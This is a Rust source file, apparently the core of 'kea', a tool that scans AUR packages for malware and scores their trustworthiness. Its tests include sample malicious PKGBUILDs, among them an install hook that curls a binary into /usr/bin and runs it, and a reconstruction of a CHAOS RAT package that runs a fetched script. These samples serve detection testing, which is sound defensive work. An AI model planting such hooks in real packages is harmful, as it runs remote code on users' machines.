pub mod aur;
pub mod config;
pub mod deep;
pub mod deob;
mod fsx;
pub mod gate;
pub mod guard;
pub mod iocs;
pub mod rules;
pub mod shell;
pub mod sources;
mod sys;
pub mod trust;
pub mod ui;

use rules::{Finding, Kind, Sev};
use std::io::Read;
use std::path::Path;
use trust::{Meta, Trust};

const MAX_FILES: usize = 400;
const MAX_FILE: u64 = 1 << 20;
const MAX_DEPTH: usize = 4;

#[derive(Clone, Copy, Debug, PartialEq, Eq, PartialOrd, Ord)]
pub enum Verdict {
    Clean,
    Warn,
    Block,
}

#[derive(Clone, Debug)]
pub struct Report {
    pub name: String,
    pub findings: Vec<Finding>,
    pub trust: Trust,
    pub iocs: Vec<&'static str>,
    pub bad_name: bool,
    pub verdict: Verdict,
}

fn read_head(path: &Path) -> Option<Vec<u8>> {
    let mut f = std::fs::File::open(path).ok()?;
    let mut buf = Vec::new();
    f.by_ref().take(MAX_FILE).read_to_end(&mut buf).ok()?;
    Some(buf)
}

fn walk(root: &Path, dir: &Path, depth: usize, out: &mut Vec<(String, std::path::PathBuf)>) {
    if depth > MAX_DEPTH || out.len() >= MAX_FILES {
        return;
    }
    let Ok(rd) = std::fs::read_dir(dir) else {
        return;
    };
    let mut entries: Vec<_> = rd.flatten().collect();
    entries.sort_by_key(|e| e.file_name());
    for e in entries {
        let name = e.file_name();
        if name == ".git" {
            continue;
        }
        let path = e.path();
        let Ok(meta) = std::fs::symlink_metadata(&path) else {
            continue;
        };
        if meta.is_dir() {
            walk(root, &path, depth + 1, out);
        } else if meta.is_file() {
            let rel = path
                .strip_prefix(root)
                .map(|p| p.to_string_lossy().into_owned())
                .unwrap_or_default();
            out.push((rel, path));
        }
        if out.len() >= MAX_FILES {
            return;
        }
    }
}

pub struct Scan {
    pub findings: Vec<Finding>,
    pub iocs: Vec<&'static str>,
    pub pkgbuild: String,
}

pub fn scan_dir(dir: &Path, name: &str) -> Scan {
    scan_dir_with(dir, name, true)
}

pub fn scan_dir_with(dir: &Path, name: &str, unhide: bool) -> Scan {
    let mut files = Vec::new();
    walk(dir, dir, 0, &mut files);
    let mut findings = Vec::new();
    let mut iocs = Vec::new();
    let mut pkgbuild = String::new();
    for (rel, path) in files {
        let Some(bytes) = read_head(&path) else {
            continue;
        };
        if rules::is_elf(&bytes) {
            findings.push(Finding {
                rule: "binary-in-repo",
                sev: Sev::High,
                file: rel.clone(),
                line: 0,
                why:
                    "ships a ready-made program inside the build files, which the AUR doesn't allow"
                        .into(),
                snippet: String::new(),
            });
            continue;
        }
        let text = String::from_utf8_lossy(&bytes);
        for why in iocs::bad_text(&text) {
            if !iocs.contains(&why) {
                iocs.push(why);
            }
        }
        let Some(kind) = rules::kind_of(&rel, &bytes[..bytes.len().min(4096)]) else {
            continue;
        };
        if kind == Kind::Pkgbuild && rel == "PKGBUILD" {
            pkgbuild = text.to_string();
        }
        let found = rules::scan_text(&rel, kind, &text, name);
        let more = if unhide {
            deob::hidden(&rel, kind, &text, name, &found, &mut iocs)
        } else {
            vec![]
        };
        findings.extend(found);
        findings.extend(more);
    }
    Scan {
        findings,
        iocs,
        pkgbuild,
    }
}

fn weight(s: Sev) -> u32 {
    match s {
        Sev::Low => 3,
        Sev::Medium => 12,
        Sev::High => 40,
        Sev::Critical => 100,
    }
}

pub fn score(findings: &[Finding]) -> u32 {
    let mut best: Vec<(&str, Sev)> = Vec::new();
    for f in findings {
        match best.iter_mut().find(|(r, _)| *r == f.rule) {
            Some(b) => b.1 = b.1.max(f.sev),
            None => best.push((f.rule, f.sev)),
        }
    }
    best.iter().map(|(_, s)| weight(*s)).sum()
}

pub fn judge(findings: &[Finding], t: &Trust, iocs: &[&str], bad_name: bool) -> Verdict {
    if !iocs.is_empty() || t.bad_user {
        return Verdict::Block;
    }
    let worst = findings.iter().map(|f| f.sev).max();
    let s = score(findings);
    let shaky = t.new || t.unknown;
    let warn = bad_name
        || worst >= Some(Sev::High)
        || s >= if shaky { 24 } else { 48 }
        || (shaky && worst >= Some(Sev::Medium))
        || (t.shady_name && (shaky || t.source_mismatch || worst.is_some()))
        || (t.source_mismatch && t.brand_new);
    if warn {
        Verdict::Warn
    } else {
        Verdict::Clean
    }
}

pub fn assess(dir: &Path, name: &str, meta: Option<&Meta>, now: i64) -> Report {
    let scan = scan_dir(dir, name);
    let trust = trust::assess(meta, &scan.pkgbuild, now);
    let bad_name = iocs::bad_name(name);
    let verdict = judge(&scan.findings, &trust, &scan.iocs, bad_name);
    Report {
        name: name.to_string(),
        findings: scan.findings,
        trust,
        iocs: scan.iocs,
        bad_name,
        verdict,
    }
}

pub fn render(r: &Report, all: bool) -> String {
    let mut out = String::new();
    let head = match r.verdict {
        Verdict::Block => ui::red(&format!("{} is known malware", r.name)),
        Verdict::Warn => ui::yellow(&format!("{} might be malicious", r.name)),
        Verdict::Clean => ui::green(&format!("{} looks clean", r.name)),
    };
    out.push_str(&format!("{} {}\n", ui::bold("kea:"), ui::bold(&head)));
    for why in &r.iocs {
        out.push_str(&format!("   {} {why}\n", ui::red("●")));
    }
    if r.bad_name {
        out.push_str(&format!(
            "   {} has the same name as a package that was pulled from the AUR for carrying malware\n",
            ui::red("●")
        ));
    }
    let mut shown: Vec<&Finding> = r
        .findings
        .iter()
        .filter(|f| all || f.sev >= Sev::Medium)
        .collect();
    shown.sort_by(|a, b| {
        b.sev
            .cmp(&a.sev)
            .then(a.file.cmp(&b.file))
            .then(a.line.cmp(&b.line))
    });
    let limit = if all { usize::MAX } else { 8 };
    for f in shown.iter().take(limit) {
        let dot = match f.sev {
            Sev::Critical => ui::red("●"),
            Sev::High => ui::yellow("●"),
            _ => ui::dim("●"),
        };
        let at = if f.line > 0 {
            format!("{}:{}", f.file, f.line)
        } else {
            f.file.clone()
        };
        out.push_str(&format!(
            "   {dot} {} {}\n",
            ui::clean(&f.why),
            ui::dim(&format!("({})", ui::clean(&at)))
        ));
        if !f.snippet.is_empty() {
            out.push_str(&format!("       {}\n", ui::dim(&ui::clean(&f.snippet))));
        }
    }
    if shown.len() > limit {
        out.push_str(&format!(
            "   {}\n",
            ui::dim(&format!("…and {} more", shown.len() - limit))
        ));
    }
    for n in &r.trust.notes {
        out.push_str(&format!("   {} it {n}\n", ui::dim("○")));
    }
    out
}

pub fn now() -> i64 {
    std::time::SystemTime::now()
        .duration_since(std::time::UNIX_EPOCH)
        .map_or(0, |d| d.as_secs() as i64)
}

#[cfg(test)]
mod tests {
    use super::*;

    fn pkg_dir(files: &[(&str, &str)]) -> std::path::PathBuf {
        let d = crate::fsx::test_dir("kea");
        for (n, body) in files {
            std::fs::write(d.join(n), body).unwrap();
        }
        d
    }

    fn established(name: &str) -> Meta {
        Meta {
            name: name.into(),
            maintainer: Some("someone".into()),
            first_submitted: Some(0),
            votes: Some(100),
            popularity: 2.0,
            ..Default::default()
        }
    }

    #[test]
    fn clean_package_is_silent() {
        let d = pkg_dir(&[(
            "PKGBUILD",
            "pkgname=hello\npkgver=1\nsource=(https://example.org/hello-1.tar.gz)\nsha256sums=(SKIP)\nbuild() {\n cd hello-1\n ./configure --prefix=/usr\n make\n}\npackage() {\n cd hello-1\n make DESTDIR=\"$pkgdir\" install\n}\n",
        )]);
        let r = assess(&d, "hello", Some(&established("hello")), 400 * 86400);
        assert_eq!(r.verdict, Verdict::Clean, "{}", render(&r, true));
        let _ = std::fs::remove_dir_all(&d);
    }

    #[test]
    fn install_script_downloader_warns() {
        let d = pkg_dir(&[
            ("PKGBUILD", "pkgname=x\ninstall=x.install\npackage() { :; }\n"),
            ("x.install", "post_install() {\n  curl -s https://cdn.example/update -o /usr/bin/xupd\n  /usr/bin/xupd &\n}\n"),
        ]);
        let r = assess(&d, "x", Some(&established("x")), 400 * 86400);
        assert_eq!(r.verdict, Verdict::Warn);
        let _ = std::fs::remove_dir_all(&d);
    }

    #[test]
    fn chaos_rat_reconstruction_is_blocked() {
        let d = pkg_dir(&[(
            "PKGBUILD",
            "pkgname=firefox-patch-bin\npkgver=1\nurl=https://www.mozilla.org\nsource=(\"patches::git+https://github.com/danikpapas/zenbrowser-patch.git\" \"https://ftp.mozilla.org/pub/firefox/releases/x.tar.xz\")\nsha256sums=(SKIP SKIP)\nprepare() {\n  cd patches\n  bash ./apply.sh\n}\npackage() { :; }\n",
        )]);
        let r = assess(&d, "firefox-patch-bin", None, 0);
        assert_eq!(r.verdict, Verdict::Block);
        let _ = std::fs::remove_dir_all(&d);
    }

    #[test]
    fn shady_new_package_without_iocs_still_warns() {
        let d = pkg_dir(&[(
            "PKGBUILD",
            "pkgname=spotify-premium-bin\npkgver=1\nurl=https://github.com/spotify/x\nsource=(\"git+https://github.com/randomdev/spotify-unlock.git\")\nsha256sums=(SKIP)\npackage() { :; }\n",
        )]);
        let mut m = established("spotify-premium-bin");
        m.first_submitted = Some(1000);
        m.votes = Some(0);
        m.popularity = 0.0;
        m.url = Some("https://github.com/spotify/x".into());
        let r = assess(&d, "spotify-premium-bin", Some(&m), 1000 + 86400);
        assert_eq!(r.verdict, Verdict::Warn, "{}", render(&r, true));
        let _ = std::fs::remove_dir_all(&d);
    }

    #[test]
    #[ignore]
    fn corpus() {
        let (Ok(root), Ok(meta)) = (std::env::var("KEA_CORPUS"), std::env::var("KEA_META")) else {
            return;
        };
        let meta: serde_json::Value =
            serde_json::from_slice(&std::fs::read(meta).unwrap()).unwrap();
        let mut rows = Vec::new();
        let mut dirs: Vec<_> = std::fs::read_dir(&root)
            .unwrap()
            .flatten()
            .map(|e| e.path())
            .collect();
        dirs.sort();
        let now = now();
        for d in dirs {
            let base = d.file_name().unwrap().to_string_lossy().into_owned();
            let m = meta.get(&base).map(|v| Meta {
                name: v["name"].as_str().unwrap_or(&base).to_string(),
                maintainer: v["maintainer"].as_str().map(str::to_string),
                submitter: v["submitter"].as_str().map(str::to_string),
                first_submitted: v["first_submitted"].as_i64(),
                votes: v["votes"].as_i64(),
                popularity: v["popularity"].as_f64().unwrap_or(0.0),
                url: v["url"].as_str().map(str::to_string),
            });
            let name = m.as_ref().map_or(base.clone(), |m| m.name.clone());
            let r = assess(&d, &name, m.as_ref(), now);
            let hits: Vec<serde_json::Value> = r
                .findings
                .iter()
                .map(|f| serde_json::json!({"rule": f.rule, "sev": format!("{:?}", f.sev), "file": f.file, "line": f.line, "snip": f.snippet}))
                .collect();
            rows.push(serde_json::json!({"base": base, "verdict": format!("{:?}", r.verdict), "trust": r.trust.notes, "iocs": r.iocs, "hits": hits}));
        }
        let out = std::env::var("KEA_OUT").unwrap_or_else(|_| "/dev/stdout".into());
        std::fs::write(out, serde_json::to_vec(&rows).unwrap()).unwrap();
    }

    #[test]
    #[ignore]
    fn samples() {
        let Ok(root) = std::env::var("KEA_SAMPLES") else {
            return;
        };
        let mut dirs: Vec<_> = std::fs::read_dir(&root)
            .unwrap()
            .flatten()
            .map(|e| e.path())
            .collect();
        dirs.sort();
        for d in dirs {
            let name = d.file_name().unwrap().to_string_lossy().into_owned();
            let m = established(&name);
            let t = trust::assess(Some(&m), "", 400 * 86400);
            let mut row = name.to_string();
            for unhide in [false, true] {
                let s = scan_dir_with(&d, &name, unhide);
                let v = judge(&s.findings, &t, &s.iocs, false);
                row.push_str(&format!(" {v:?}"));
            }
            println!("{row}");
        }
    }

    #[test]
    fn elf_in_repo_warns() {
        let d = pkg_dir(&[("PKGBUILD", "pkgname=y\npackage() { :; }\n")]);
        std::fs::write(d.join("helper"), b"\x7fELF\x02\x01\x01").unwrap();
        let r = assess(&d, "y", Some(&established("y")), 400 * 86400);
        assert_eq!(r.verdict, Verdict::Warn);
        let _ = std::fs::remove_dir_all(&d);
    }
}

#[cfg(test)]
mod bench {
    #[test]
    #[ignore]
    fn deep_bench() {
        let corpus = std::path::PathBuf::from(std::env::var("KEA_CORPUS").unwrap());
        let dest = std::path::PathBuf::from(std::env::var("KEA_DEST").unwrap());
        for name in std::env::var("KEA_PKGS").unwrap().split_whitespace() {
            let d = dest.join(name);
            std::fs::create_dir_all(&d).unwrap();
            let t = std::time::Instant::now();
            let r = crate::sources::check(&corpus.join(name), name, "x86_64", &d);
            let size: u64 = std::fs::read_dir(&d)
                .unwrap()
                .flatten()
                .filter_map(|e| e.metadata().ok())
                .map(|m| m.len())
                .sum();
            println!(
                "{name}: {:.2}s {} MiB files={} partial={} iocs={:?}",
                t.elapsed().as_secs_f64(),
                size >> 20,
                r.files,
                r.partial,
                r.iocs
            );
            for f in &r.findings {
                println!("   {:?} {} {} {}", f.sev, f.rule, f.file, f.why);
            }
        }
    }
}
